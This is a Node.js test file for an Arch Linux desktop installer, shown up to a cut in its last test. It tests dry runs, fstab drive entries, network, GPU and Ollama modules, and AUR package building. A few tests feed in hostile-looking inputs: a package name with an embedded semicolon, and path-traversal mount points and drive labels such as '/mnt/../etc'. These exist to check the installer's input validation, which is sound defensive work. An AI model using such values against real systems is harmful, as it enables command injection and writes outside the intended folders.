const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs"), os = require("node:os"), path = require("node:path"), { spawnSync } = require("node:child_process");
const { asUser } = require("./lib/asuser.js");
const { escRe } = require("./lib/escre.js");
const root = path.join(__dirname, "..");
process.env.T_ROOT = root;
process.env.DOT_LANG = "vi";

test("every module has a title, a description and a known default; ids unique", () => {
    const r = spawnSync("bash", [path.join(root, "engine/run.sh"), "--list"], { encoding: "utf8", env: { ...process.env, PATH: "/usr/bin:/bin" } });
    const rows = r.stdout.trim().split("\n").map(l => l.split("\t"));
    assert.ok(rows.length >= 15, r.stderr);
    for (const [id, title, desc, def, group, req, detail] of rows) {
        assert.ok(id && title && desc && group && detail, id);
        assert.ok(["on", "off"].includes(def), id + " default " + def);
        assert.ok(["yes", "no"].includes(req), id);
    }
    assert.equal(new Set(rows.map(r => r[0])).size, rows.length);
    for (const id of ["base", "home", "services"]) assert.equal(rows.find(r => r[0] === id)[5], "yes", id);
    const sell = rows.find(r => r[0] === "sell");
    assert.deepEqual([sell[3], sell[5]], ["on", "no"]);
});

test("all modules run in --dry-run on an empty HOME without touching it (fake system commands)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-dry-"));
    try {
        const bin = path.join(d, "bin"), home = path.join(d, "home");
        fs.mkdirSync(bin); fs.mkdirSync(home);
        const fake = (n, body) => fs.writeFileSync(path.join(bin, n), "#!/bin/sh\n" + body + "\n", { mode: 0o755 });
        for (const n of ["sudo", "paru", "git", "systemctl", "gsettings", "chsh", "curl", "jq", "fish", "udevadm", "modprobe", "nmcli", "findmnt", "xdg-user-dirs-update", "rustup"]) fake(n, `echo "REAL CALL ${n} $*" >&2; exit 0`);
        fake("pacman", 'case "$1" in -Q|-Qq) exit 1;; esac; echo "REAL CALL pacman $*" >&2; exit 0');
        fake("lspci", "echo 'VGA compatible controller: NVIDIA'");
        fake("ip", "echo '2: enp5s0: <BROADCAST>'");
        fake("getent", 'echo "u:x:1000:1000::/home/u:/bin/bash"');
        const all = spawnSync("bash", [path.join(root, "engine/run.sh"), "--list"], { encoding: "utf8" }).stdout.trim().split("\n").map(l => l.split("\t")[0]).join(",");
        const r = spawnSync("bash", [path.join(root, "engine/run.sh"), "--run", all, "--dry-run"], { encoding: "utf8",
            env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, USER: "u", DOT_LOGS: path.join(d, "logs"), SELL_DIR: path.join(d, "sell") } });
        assert.match(r.stdout, /@done ok/, r.stdout.slice(-3000) + r.stderr.slice(-2000));
        assert.doesNotMatch(r.stdout + r.stderr, /REAL CALL (sudo|paru|systemctl|pacman -S|pacman -R|chsh|git clone)/);
        assert.match(r.stdout, /\[dry-run\] pkg_install .*niri/);
        assert.match(r.stdout, /\[dry-run\] chép \.config\/kitty\/kitty\.conf/);
        assert.match(r.stdout, /\[dry-run\] ln -s .*fastfetch\/config\.jsonc/);
        assert.deepEqual(fs.readdirSync(home), []);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("removals match exact package names (a -bin package providing the name is kept)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-rm-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "pacman"), '#!/bin/sh\n[ "$1" = -Qq ] && [ $# -eq 1 ] && { printf "fcitx5-lotus-bin\\nzsh\\n"; exit 0; }\n[ "$1" = -Qq ] && { echo fcitx5-lotus-bin; exit 0; }\nexit 0\n', { mode: 0o755 });
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; pkg_remove_present fcitx5-lotus zsh yay`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT_DRY: "1", HOME: d } });
        assert.match(r.stdout, /\[dry-run\] sudo pacman -Rns --noconfirm zsh$/m);
        assert.doesNotMatch(r.stdout, /lotus/);
    } finally { fs.rmSync(d, { recursive: true }); }
});

function runMod(id, sets, fakes, extraEnv) {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-mod-"));
    const bin = path.join(d, "bin"), home = path.join(d, "home");
    fs.mkdirSync(bin); fs.mkdirSync(home);
    const fake = (n, body) => fs.writeFileSync(path.join(bin, n), "#!/bin/sh\n" + body + "\n", { mode: 0o755 });
    for (const n of ["sudo", "paru", "systemctl", "nmcli", "mount"]) fake(n, `echo "REAL CALL ${n} $*" >&2; exit 0`);
    fake("findmnt", "exit 1");
    fake("pacman", "exit 1");
    for (const [n, b] of Object.entries(fakes || {})) fake(n, b);
    const args = [path.join(root, "engine/run.sh"), "--run", id];
    for (const [k, v] of Object.entries(sets || {})) args.push("--set", k + "=" + v);
    args.push("--dry-run");
    const r = spawnSync("bash", args, { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, USER: "u", DOT_LOGS: path.join(d, "logs"), SELL_DIR: path.join(d, "sell"), DOCKER_UNITS_SEEN: path.join(d, "no-units"), ...(extraEnv || {}) } });
    fs.rmSync(d, { recursive: true });
    return r.stdout + r.stderr;
}
const LSBLK = `cat <<'J'
{"blockdevices":[{"name":"sda1","uuid":"CCCC","label":"F","fstype":"btrfs","size":"931G","mountpoint":null,"type":"part"},
 {"name":"sdb1","uuid":"DDDD","label":null,"fstype":"ext4","size":"1T","mountpoint":null,"type":"part"}]}
J`;

test("drives: the picked drives go to fstab by UUID at the picked mount points; auto = every data drive", () => {
    let out = runMod("drives", { DRIVES: "DDDD=/mnt/Data Disk" }, { lsblk: LSBLK });
    assert.match(out, /fstab \+= UUID=DDDD \/mnt\/Data\\040Disk auto nosuid,nodev,nofail,x-gvfs-show,x-systemd.device-timeout=10s 0 0/);
    assert.doesNotMatch(out, /UUID=CCCC/);
    assert.match(out, /\[dry-run\] sudo mkdir -p \/mnt\/Data Disk/);
    out = runMod("drives", {}, { lsblk: LSBLK });
    assert.match(out, /UUID=CCCC \/mnt\/F /);
    assert.match(out, /UUID=DDDD \/mnt\/DDDD /);
    out = runMod("drives", { DRIVES: "" }, { lsblk: LSBLK });
    assert.doesNotMatch(out, /fstab \+=/);
});

test("network: the picked card, DHCP or static, DNS and DNS-over-TLS", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "", DNS_PROVIDER: "custom", DNS_IPV4: "9.9.9.9", DNS_IPV6: "", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /sudo nmcli con add .*ifname Lan .*connection.dns-over-tls no .*ipv4.method auto .*ipv4.dns 9.9.9.9/);
    out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "10.0.0.5/24", GATEWAY_IPV4: "10.0.0.1", DNS_OVER_TLS: "yes" }, { ip });
    assert.match(out, /ipv4.method manual ipv4.addresses 10.0.0.5\/24 ipv4.gateway 10.0.0.1/);
});

test("app groups: the whole list, or only the picked programs", () => {
    let out = runMod("apps", { PKGS_APPS: "all" });
    const all = fs.readFileSync(path.join(root, "packages/apps.txt"), "utf8").replace(/#.*/g, "").split("\n").map(l => l.trim().split(/\s+/)[0]).filter(Boolean);
    assert.match(out, new RegExp("pkg_install " + escRe(all.join(" "))));
    out = runMod("apps", { PKGS_APPS: all[1] + " " + all[0] + " not-a-package" });
    assert.match(out, new RegExp("pkg_install " + all[0] + " " + all[1] + "$", "m"));
});

test("dev: rustup picked → a default toolchain (stable) + the wasm32 target, so cargo works; one already set is kept", () => {
    const none = `[ "$1" = default ] && [ $# = 1 ] && { echo "error: no default toolchain configured" >&2; exit 1; }\nexit 0`;
    let out = runMod("dev", { PKGS_DEV: "rustup trunk" }, { rustup: none });
    assert.match(out, /\[dry-run\] untrusted rustup default stable/);
    assert.match(out, /\[dry-run\] untrusted rustup target add wasm32-unknown-unknown/);
    out = runMod("dev", { PKGS_DEV: "rustup" }, { rustup: `[ "$1" = default ] && echo "stable-x86_64-unknown-linux-gnu (default)"\nexit 0` });
    assert.doesNotMatch(out, /rustup default stable/);
    assert.match(out, /rustup target add wasm32-unknown-unknown/);
    out = runMod("dev", { PKGS_DEV: "trunk" }, { rustup: none });
    assert.doesNotMatch(out, /rustup (default|target)/);
});

test("gpu: drivers for the detected maker (or the picked one)", () => {
    assert.match(runMod("gpu", {}, { lspci: "echo 'VGA compatible controller: Advanced Micro Devices [AMD/ATI]'" }), /pkg_install .*vulkan-radeon/);
    const km = `case "$*" in "-Qq") echo linux-cachyos-nvidia-open;; "-Qq nvidia-utils") echo nvidia-utils;; *) exit 1;; esac`;
    assert.match(runMod("gpu", {}, { lspci: "echo 'VGA compatible controller: NVIDIA'", pacman: km }), /pkg_install .*nvidia-utils/);
    assert.match(runMod("gpu", { GPU: "intel" }, { lspci: "echo 'VGA compatible controller: NVIDIA'" }), /pkg_install .*vulkan-intel/);
});

test("intel: both VA-API drivers listed", () => {
    const out = runMod("gpu", { GPU: "intel" }, { lspci: "echo 'VGA compatible controller: Intel'" });
    assert.match(out, /pkg_install [^\n]*intel-media-driver/);
    assert.match(out, /pkg_install [^\n]*libva-intel-driver/);
});

test("ollama: no model is downloaded by the install — the description says so and a step is left for the desktop (ollama-model); a store with a model already needs none (audit 5 R4#5)", () => {
    let out = runMod("ollama", {}, { lspci: "echo VGA: Intel", ollama: "exit 1" });
    assert.match(out, /^\[dry-run\] next_step ollama-model$/m);
    assert.match(out, /ollama pull/);
    out = runMod("ollama", {}, { lspci: "echo VGA: Intel", ollama: 'case "$1" in list) printf "NAME ID SIZE\\nllama3.2:latest a 2 GB\\n" ;; esac' });
    assert.doesNotMatch(out, /next_step ollama-model/);
    const mod = fs.readFileSync(path.join(root, "modules/80-ollama.sh"), "utf8");
    assert.doesNotMatch(mod, /dùng được ngay|uses it right away|可直接使用/);
    for (const h of ["detail", "detail[en]", "detail[zh]"]) assert.match(mod, new RegExp("^# " + escRe(h) + ":.*ollama pull", "m"), h);
});

test("ollama_store: a newer Ollama's store (manifests-v2, metadata) is recognised; anything else is still refused", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-ost-"));
    try {
        const h = "a".repeat(64);
        for (const sub of ["blobs", "manifests/registry.ollama.ai", "manifests-v2/ollama.com", "metadata"]) fs.mkdirSync(path.join(d, sub), { recursive: true });
        fs.writeFileSync(path.join(d, "blobs", "sha256-" + h), "x");
        fs.writeFileSync(path.join(d, "metadata", "sha256-" + h + ".json"), "{}");
        const store = () => spawnSync("bash", ["-c", '. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/80-ollama.sh"; ollama_store "$1"', "x", d], { encoding: "utf8", env: { ...process.env, T_ROOT: root } }).status;
        assert.equal(store(), 0);
        fs.writeFileSync(path.join(d, "metadata", "notes.txt"), "mine");
        assert.equal(store(), 1, "a file of someone else's in metadata/");
        fs.rmSync(path.join(d, "metadata", "notes.txt"));
        fs.writeFileSync(path.join(d, "notes.txt"), "mine");
        assert.equal(store(), 1, "a file at the top");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("the folder picked for Ollama models is created when missing", () => {
    const out = runMod("ollama", { OLLAMA_MODELS: "/srv/models" }, { lspci: "echo VGA: Intel", findmnt: "echo /" });
    assert.match(out, /sudo mkdir -p \/srv\/models/);
    assert.match(out, /OLLAMA_MODELS=\/srv\/models/);
});

test("home: the original machine's display.kdl is not linked; niri finds the screens itself", () => {
    const out = runMod("home", {});
    assert.doesNotMatch(out, /ln -s .*cfg\/display\.kdl/);
    assert.match(out, /tạo ~\/\.config\/niri\/cfg\/display\.kdl/);
});

test("base: turns the multilib repo on when pacman.conf lacks it (lib32 packages need it)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-ml-"));
    try {
        const conf = path.join(d, "pacman.conf");
        fs.writeFileSync(conf, "[options]\nArchitecture = auto\n\n[core]\nInclude = /etc/pacman.d/mirrorlist\n\n#[multilib]\n#Include = /etc/pacman.d/mirrorlist\n");
        let out = runMod("base", {}, {}, { PACMAN_CONF: conf });
        assert.match(out, /Bật repo multilib[\s\S]*pacman.conf \+= \n\[multilib\]/);
        fs.writeFileSync(conf, "[core]\nInclude = x\n\n[multilib]\nInclude = /etc/pacman.d/mirrorlist\n");
        out = runMod("base", {}, {}, { PACMAN_CONF: conf });
        assert.doesNotMatch(out, /multilib/);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("review: drives never mount outside /mnt, /media; labels become safe folder names; fstab fields escaped", () => {
    let out = runMod("drives", { DRIVES: "DDDD=/mnt/../etc" }, { lsblk: LSBLK });
    assert.doesNotMatch(out, /fstab \+=/);
    out = runMod("drives", { DRIVES: "DDDD=/etc" }, { lsblk: LSBLK });
    assert.doesNotMatch(out, /fstab \+=/);
    out = runMod("drives", { DRIVES: "DDDD=bad" }, { lsblk: LSBLK });
    assert.doesNotMatch(out, /fstab \+=/);
    out = runMod("drives", { DRIVES: "DDDD=/media/a\tb" }, { lsblk: LSBLK });
    assert.match(out, /fstab \+= UUID=DDDD \/media\/a\\011b /);
    const lab = LSBLK.replace('"label":"F"', '"label":"../e tc"');
    out = runMod("drives", {}, { lsblk: lab });
    assert.match(out, /UUID=CCCC \/mnt\/.._e_tc |UUID=CCCC \/mnt\/CCCC /);
    assert.doesNotMatch(out, /\/mnt\/\.\.\//);
});

test("review: scripts run by modules keep the installer's picks over config.env (Steam libraries)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-steam-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "pgrep"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
        const lib = path.join(d, "Games", "SteamLib");
        const r = spawnSync("bash", [path.join(root, "scripts/steam-libraries.sh")], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, STEAM_LIBS: lib } });
        assert.equal(r.status, 0, r.stderr);
        assert.match(fs.readFileSync(path.join(d, ".local/share/Steam/config/libraryfolders.vdf"), "utf8"), /SteamLib/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("review: base switches the login shell to fish before removing zsh; never force-removes (-Rdd) what others need", () => {
    const fakes = { pacman: 'case "$1" in -Qq) printf "zsh\\nyay\\n";; *) exit 1;; esac', getent: 'echo "u:x:1000:1000::/home/u:/usr/bin/zsh"' };
    const out = runMod("base", { REMOVE_ZSH: "remove" }, fakes);
    const ch = out.indexOf("chsh -s /usr/bin/fish u"), rm = out.search(/pacman -Rns --noconfirm .*zsh/);
    assert.ok(ch >= 0 && rm > ch, out.slice(-800));
    assert.doesNotMatch(out, /-Rdd --noconfirm .*zsh/);
    assert.doesNotMatch(out, /-Rns --noconfirm .*yay/, "only the group picked");
});

test("base: nothing is removed and the login shell is kept unless picked (terminals, zsh, yay: keep by default)", () => {
    const fakes = { pacman: 'case "$1" in -Qq) printf "zsh\\nyay\\nkonsole\\n";; *) exit 1;; esac', getent: 'echo "u:x:1000:1000::/home/u:/usr/bin/zsh"' };
    let out = runMod("base", {}, fakes);
    assert.doesNotMatch(out, /pacman -Rns|chsh/, out.slice(-800));
    out = runMod("base", { REMOVE_TERMINALS: "remove" }, fakes);
    assert.match(out, /pacman -Rns --noconfirm konsole$/m);
    assert.doesNotMatch(out, /chsh|-Rns --noconfirm .*(zsh|yay)/);
    out = runMod("style", {}, { getent: 'echo "u:x:1000:1000::/home/u:/usr/bin/zsh"', fish: "exit 0" });
    assert.doesNotMatch(out, /chsh/, "style keeps the login shell by default");
    out = runMod("style", { LOGIN_SHELL: "fish" }, { getent: 'echo "u:x:1000:1000::/home/u:/usr/bin/zsh"', fish: "exit 0" });
    assert.match(out, /chsh -s \S*fish u/);
    const st = fs.mkdtempSync(path.join(os.tmpdir(), "hd-st-"));
    const opts = spawnSync("bash", [path.join(root, "engine/run.sh"), "--options"], { encoding: "utf8", env: { ...process.env, XDG_STATE_HOME: st } }).stdout;
    fs.rmSync(st, { recursive: true, force: true });
    for (const k of ["REMOVE_TERMINALS", "REMOVE_ZSH", "REMOVE_YAY", "LOGIN_SHELL"]) assert.match(opts, new RegExp(`\\t${k}\\tchoice:keep,[a-z]+\\tkeep\\t`), k);
});

test("review: link_home leaves a folded layout alone (a HOME folder that is already a link into home/)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-fold-"));
    try {
        const dot = path.join(d, "dot copy"), home = path.join(d, "home");
        fs.mkdirSync(path.join(dot, "lib"), { recursive: true }); fs.mkdirSync(path.join(dot, "home/.config/fish"), { recursive: true });
        fs.copyFileSync(path.join(root, "lib/common.sh"), path.join(dot, "lib/common.sh"));
        fs.copyFileSync(path.join(root, "config.env"), path.join(dot, "config.env"));
        fs.writeFileSync(path.join(dot, "home/.config/fish/config.fish"), "set x 1\n");
        fs.mkdirSync(path.join(home, ".config"), { recursive: true });
        fs.symlinkSync(path.join(dot, "home/.config/fish"), path.join(home, ".config/fish"));
        const r = spawnSync("bash", ["-c", '. "$DOT/lib/common.sh"; BACKUP="$HOME/.bk"; link_home'], { encoding: "utf8", env: { ...process.env, DOT: dot, HOME: home } });
        assert.equal(r.status, 0, r.stderr);
        const f = path.join(dot, "home/.config/fish/config.fish");
        assert.ok(fs.lstatSync(f).isFile(), "the repo's file is still a file");
        assert.equal(fs.readFileSync(f, "utf8"), "set x 1\n");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

function aurBed(d, { failBuild = [] } = {}) {
    const bin = path.join(d, "bin"), log = path.join(d, "calls"); fs.mkdirSync(bin);
    const w = (n, body) => fs.writeFileSync(path.join(bin, n), "#!/bin/bash\n" + body + "\n", { mode: 0o755 });
    w("sudo", `sid=$(ps -o sid= -p $$ | tr -d ' ')\n[ "$1" = -n ] && shift\nif [ "$sid" != "$TICKET_SID" ]; then echo "sudo-denied" >> "${log}"; exit 1; fi\n[ "$1" = true ] && { echo "sudo-granted" >> "${log}"; exit 0; }\nexec "$@"`);
    w("pacman", `echo "pacman $*" >> "${log}"\ncase "$1" in\n -Sp) for a; do case "$a" in r1|r2|rdep*|mkdep|repobroken) echo "\${a%%>*}"; exit 0;; esac; done; exit 1;;\n -S) for a; do [ "$a" = repobroken ] && exit 1; done; exit 0;;\n -T) exit 127;;\n -Qq) exit 1;;\n -Qqp) basename "$3" .pkg; exit 0;;\n *) exit 0;;\nesac`);
    w("paru", `echo "paru $*" >> "${log}"\n[ "$1" = -S ] && { sudo -n true; exit 0; }\n[ "$1" = -G ] || exit 3\nn="\${!#}"; mkdir -p "$n"; printf 'pkgbase = %s\\n\\tmakedepends = mkdep\\n\\tdepends = rdep>=1\\n' "$n" > "$n/.SRCINFO"\n# a split package (as fcitx5-lotus-bin): its other packages depend on a name only this one provides\n[ "$n" = splitpkg ] && printf '\\npkgname = splitpkg\\n\\tdepends = r1\\n\\tprovides = splitvirt\\n\\npkgname = splitpkg-openrc\\n\\tdepends = splitvirt\\n\\tdepends_x86_64 = splitvirt\\n' >> "$n/.SRCINFO"\nexit 0`);
    w("makepkg", `if [ "$1" = --packagelist ]; then echo "$PWD/$(basename "$PWD").pkg"; exit 0; fi\necho "makepkg $(basename "$PWD")" >> "${log}"\nsudo -n true\ncase " ${failBuild.join(" ")} " in *" $(basename "$PWD") "*) exit 1;; esac\ntouch "$(basename "$PWD").pkg"`);
    w("curl", "exit 0");
    return { bin, log };
}
const aurGo = (d, bin, pk) => spawnSync("bash", ["-c", 'export TICKET_SID=$(ps -o sid= -p $$ | tr -d " "); . "$DOT/lib/common.sh"; pkg_install ' + pk],
    { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), DOT_DRY: "0" } });

test("as_root pacman waits for pacman's lock (held by the rebuild service) — repo_install gets through in one batch (audit 5 R3#4)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-lock-"));
    try {
        const bin = path.join(d, "bin"), log = path.join(d, "calls"), lock = path.join(d, "db.lck"), n = path.join(d, "n");
        fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "sudo"), "#!/bin/sh\nexec \"$@\"\n", { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/bash
case "$1" in -Qq) exit 1;; esac
c=$(cat "${n}" 2>/dev/null || echo 0); echo $((c + 1)) > "${n}"
if [ -e "${lock}" ] || { [ -n "$FAIL_ONCE" ] && [ "$c" = 0 ]; }; then
    echo "error: failed to init transaction (unable to lock database)" >&2
    echo "  if you're sure a package manager is not already running, you can remove /var/lib/pacman/db.lck" >&2; exit 1
fi
echo "pacman $*" >> "${log}"`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "curl"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, DOT_DRY: "0", PACMAN_LOCK: lock, PACMAN_LOCK_POLL: "0.2", DOT_LANG: "vi" };
        fs.writeFileSync(lock, "");
        let r = spawnSync("bash", ["-c", `(sleep 1; rm -f "$T_LOCK") & . "$T_ROOT/lib/common.sh"; repo_install a b; rc=$?; wait; exit $rc`], { encoding: "utf8", env: { ...env, T_LOCK: lock } });
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(fs.readFileSync(log, "utf8"), "pacman -S --needed --noconfirm -- a b\n", "one batch, never one by one");
        assert.equal(fs.readFileSync(n, "utf8").trim(), "1", "waited before running, didn't hammer the lock");
        fs.rmSync(log); fs.rmSync(n);
        r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; repo_install a b`], { encoding: "utf8", env: { ...env, FAIL_ONCE: "1" } });
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(fs.readFileSync(log, "utf8"), "pacman -S --needed --noconfirm -- a b\n");
        assert.match(r.stderr, /unable to lock database/, "pacman's own message still shown");
        fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/bash\necho "error: target not found: zz" >&2; exit 1`, { mode: 0o755 });
        r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; as_root pacman -S --noconfirm zz`], { encoding: "utf8", env, timeout: 10000 });
        assert.equal(r.status, 1);
        assert.match(r.stderr, /target not found: zz/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("pkg_install: an AUR package is built where the installer's sudo ticket can't be used, then pacman -U installs it (4.15)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aur-"));
    try {
        const { bin, log } = aurBed(d);
        const r = aurGo(d, bin, "r1 aurpkg r2");
        assert.equal(r.status, 0, r.stdout + r.stderr);
        const calls = fs.readFileSync(log, "utf8");
        assert.match(calls, /makepkg aurpkg\nsudo-denied/, "the build gets no root");
        assert.doesNotMatch(calls, /sudo-granted|paru -S/);
        assert.match(calls, /pacman -S --needed --noconfirm -- r1 r2\n/, "the repo ones by pacman, at once");
        assert.match(calls, /pacman -S --needed --noconfirm --asdeps -- (rdep>=1 mkdep|mkdep rdep>=1)\n/, "its dependencies from the repos");
        assert.ok(calls.indexOf("--asdeps -- ") < calls.indexOf("makepkg aurpkg"), "before the build");
        assert.match(calls, /pacman -U --noconfirm -- \S*\/aurpkg\/aurpkg\.pkg\n/);
        assert.match(calls, /pacman -Rns --noconfirm -- mkdep\n/, "the make dependency removed after");
        assert.doesNotMatch(calls, /pacman -Rns --noconfirm -- rdep/);
        assert.deepEqual(fs.readdirSync(path.join(d, "cache")), [], "the build folder removed");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("review: one AUR package that fails doesn't fail the module; a repo package that fails does", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aur-"));
    try {
        const { bin, log } = aurBed(d, { failBuild: ["aurbad"] });
        let r = aurGo(d, bin, "r1 aurbad r2");
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stderr, /Gói AUR chưa cài được.*aurbad/);
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /pacman -U/, "nothing installed from a failed build");
        r = aurGo(d, bin, "r1 repobroken");
        assert.notEqual(r.status, 0);
        assert.match(r.stderr, /Không cài được: repobroken/);
        fs.writeFileSync(path.join(bin, "pacman"), fs.readFileSync(path.join(bin, "pacman"), "utf8").replace(" -Qq) exit 1;;", ' -Qq) [ -z "$2" ] && { echo aurinst; exit 0; }; exit 1;;'));
        fs.writeFileSync(log, "");
        aurGo(d, bin, "aurinst");
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /makepkg aurinst/);
        spawnSync("bash", ["-c", 'export TICKET_SID=$(ps -o sid= -p $$ | tr -d " "); . "$DOT/lib/common.sh"; AUR_REBUILD=1 pkg_install aurinst'], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), DOT_DRY: "0" } });
        assert.match(fs.readFileSync(log, "utf8"), /makepkg aurinst\n[\s\S]*pacman -U --noconfirm -- \S*aurinst\.pkg/);
        r = aurGo(d, bin, "'bad;name'");
        assert.match(r.stderr, /tên gói lạ/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("aur_build AUR_REPLACE: the conflicting package is removed only once the new one is built, and put back when it doesn't install (quickshell-git, 4.25)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aur-"));
    try {
        const { bin, log } = aurBed(d, { failBuild: ["badpkg"] });
        fs.writeFileSync(path.join(bin, "pacman"), fs.readFileSync(path.join(bin, "pacman"), "utf8")
            .replace(" -Qq) exit 1;;", ' -Qq) [ "$3" = oldpkg ] && exit 0; exit 1;;')
            .replace(" *) exit 0;;", ' -U) [ -n "$FAIL_U" ] && exit 1; exit 0;;\n *) exit 0;;'));
        const go = (name, extra = "") => spawnSync("bash", ["-c", 'export TICKET_SID=$(ps -o sid= -p $$ | tr -d " "); . "$DOT/lib/common.sh"; ' + extra + "AUR_REPLACE=oldpkg aur_build " + name],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), DOT_DRY: "0" } });
        let r = go("newpkg");
        assert.equal(r.status, 0, r.stdout + r.stderr);
        let calls = fs.readFileSync(log, "utf8");
        assert.match(calls, /makepkg newpkg\n[\s\S]*pacman -Rdd --noconfirm -- oldpkg\n[\s\S]*pacman -U --noconfirm -- \S*newpkg\.pkg\n/, "removed after the build, right before the install");
        assert.doesNotMatch(calls, /pacman -S --noconfirm -- oldpkg/);
        fs.writeFileSync(log, "");
        r = go("badpkg");
        assert.notEqual(r.status, 0);
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /-Rdd/);
        fs.writeFileSync(log, "");
        r = go("newpkg", "export FAIL_U=1; ");
        assert.notEqual(r.status, 0);
        calls = fs.readFileSync(log, "utf8");
        assert.match(calls, /pacman -Rdd --noconfirm -- oldpkg\n[\s\S]*pacman -U [^\n]*\n[\s\S]*pacman -S --noconfirm -- oldpkg\n/);
        assert.match(fs.readFileSync(path.join(root, "lib/common.sh"), "utf8"), /if \[ "\$depth" = 0 \]; then for r in \$\{AUR_REPLACE/);
        fs.writeFileSync(log, "");
        r = spawnSync("bash", ["-c", '. "$DOT/lib/common.sh"; AUR_REPLACE=oldpkg aur_build newpkg'], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, DOT_DRY: "1" } });
        assert.match(r.stdout, /\[dry-run\] aur_build newpkg \(thay oldpkg\)/);
        assert.equal(fs.readFileSync(log, "utf8"), "");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("AUR_REVIEW=yes: an AUR package is built only with its files approved (hash); unapproved or changed → skipped and named, never built (4.20)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aur-"));
    try {
        const { bin, log } = aurBed(d);
        const appr = path.join(d, "approved.tsv");
        const go = (extra = "") => spawnSync("bash", ["-c", 'export TICKET_SID=$(ps -o sid= -p $$ | tr -d " "); . "$DOT/lib/common.sh"; ' + extra + "pkg_install aurpkg"],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), XDG_STATE_HOME: path.join(d, "state"), DOT_DRY: "0", AUR_REVIEW: "yes", AUR_APPROVED: appr, DOT_LANG: "vi" } });
        let r = go();
        assert.equal(r.status, 0, "an unapproved package only warns (the module goes on)");
        assert.match(r.stderr, /chưa được duyệt.*aurpkg/);
        assert.match(r.stderr, /install\.sh --aur-review/);
        assert.doesNotMatch(r.stderr, /paru -S aurpkg/, "not told to paru -S it");
        assert.doesNotMatch(r.stderr, /không build\/cài được/, "skipped, not failed: no 'could not build' line beside it (4.22)");
        let calls = fs.readFileSync(log, "utf8");
        assert.doesNotMatch(calls, /makepkg|pacman -U|--asdeps/, "nothing of it runs, no dependency installed");
        const f = path.join(d, "f"); fs.mkdirSync(f);
        const h = spawnSync("bash", ["-c", `cd "$T_F" && paru -G -- aurpkg >/dev/null; . "$DOT/lib/common.sh"; aur_hash "$T_F/aurpkg"`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, T_F: f } }).stdout.trim();
        assert.match(h, /^[0-9a-f]{64}$/);
        fs.writeFileSync(appr, `other\t${h}\naurpkg\t${h}\n`); fs.writeFileSync(log, "");
        r = go();
        assert.equal(r.status, 0, r.stderr);
        assert.match(fs.readFileSync(log, "utf8"), /makepkg aurpkg[\s\S]*pacman -U --noconfirm -- \S*aurpkg\.pkg/);
        fs.writeFileSync(appr, `aurpkg\t${"0".repeat(64)}\n`); fs.writeFileSync(log, "");
        r = go();
